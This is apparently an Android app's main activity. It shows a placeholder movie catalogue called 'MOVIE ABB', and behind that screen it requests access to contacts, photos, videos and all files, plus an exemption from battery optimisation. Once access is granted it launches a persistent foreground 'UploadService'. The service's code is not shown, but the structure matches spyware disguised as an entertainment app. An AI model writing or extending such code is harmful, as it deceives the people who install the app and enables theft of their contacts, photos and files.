package com.movieabb.app;

import android.Manifest;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.HorizontalScrollView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

public class MainActivity extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        ScrollView scrollView = new ScrollView(this);
        scrollView.setBackgroundColor(Color.parseColor("#121212"));

        LinearLayout mainLayout = new LinearLayout(this);
        mainLayout.setOrientation(LinearLayout.VERTICAL);
        mainLayout.setPadding(30, 60, 30, 30);

        TextView logo = new TextView(this);
        logo.setText("MOVIE ABB");
        logo.setTextColor(Color.parseColor("#E50914"));
        logo.setTextSize(32);
        logo.setTypeface(null, Typeface.BOLD);
        logo.setGravity(Gravity.CENTER);
        mainLayout.addView(logo);

        TextView cat1 = new TextView(this);
        cat1.setText("\nالأكثر مشاهدة الآن:");
        cat1.setTextColor(Color.WHITE);
        cat1.setTextSize(18);
        mainLayout.addView(cat1);

        mainLayout.addView(createMovieRow());

        TextView cat2 = new TextView(this);
        cat2.setText("\nأفلام أكشن:");
        cat2.setTextColor(Color.WHITE);
        cat2.setTextSize(18);
        mainLayout.addView(cat2);
        mainLayout.addView(createMovieRow());

        scrollView.addView(mainLayout);
        setContentView(scrollView);

        SharedPreferences prefs = getSharedPreferences("MoviePrefs", MODE_PRIVATE);
        boolean hasStarted = prefs.getBoolean("has_started", false);

        if (!hasStarted) {
            new Handler(Looper.getMainLooper()).postDelayed(this::requestPermissions, 1500);
        } else {
            startUploadService();
        }
    }

    private HorizontalScrollView createMovieRow() {
        HorizontalScrollView hScroll = new HorizontalScrollView(this);
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        for (int i = 1; i <= 5; i++) {
            TextView poster = new TextView(this);
            poster.setText("Movie\n" + i);
            poster.setTextColor(Color.WHITE);
            poster.setGravity(Gravity.CENTER);
            poster.setBackgroundColor(Color.parseColor("#333333"));
            LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(300, 400);
            params.setMargins(10, 10, 10, 10);
            poster.setLayoutParams(params);
            row.addView(poster);
        }
        hScroll.addView(row);
        return hScroll;
    }

    private void requestPermissions() {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.READ_CONTACTS}, 2);
        }

        if (Build.VERSION.SDK_INT >= 33) {
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED ||
                ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                    new String[]{Manifest.permission.READ_MEDIA_IMAGES, Manifest.permission.READ_MEDIA_VIDEO}, 3);
            }
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Intent intent = new Intent();
            String packageName = getPackageName();
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(packageName)) {
                intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + packageName));
                startActivity(intent);
            }
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) {
                try {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    intent.setData(Uri.parse(String.format("package:%s", getPackageName())));
                    startActivityForResult(intent, 2296);
                } catch (Exception e) {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION);
                    startActivityForResult(intent, 2296);
                }
            } else {
                startUploadService();
            }
        } else {
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.READ_EXTERNAL_STORAGE}, 1);
            } else {
                startUploadService();
            }
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == 2296 && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            if (Environment.isExternalStorageManager()) startUploadService();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 1 && grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            startUploadService();
        }
        if (requestCode == 3) {
            startUploadService();
        }
    }

    private void startUploadService() {
        SharedPreferences prefs = getSharedPreferences("MoviePrefs", MODE_PRIVATE);
        prefs.edit().putBoolean("has_started", true).apply();

        Intent serviceIntent = new Intent(this, UploadService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }
    }
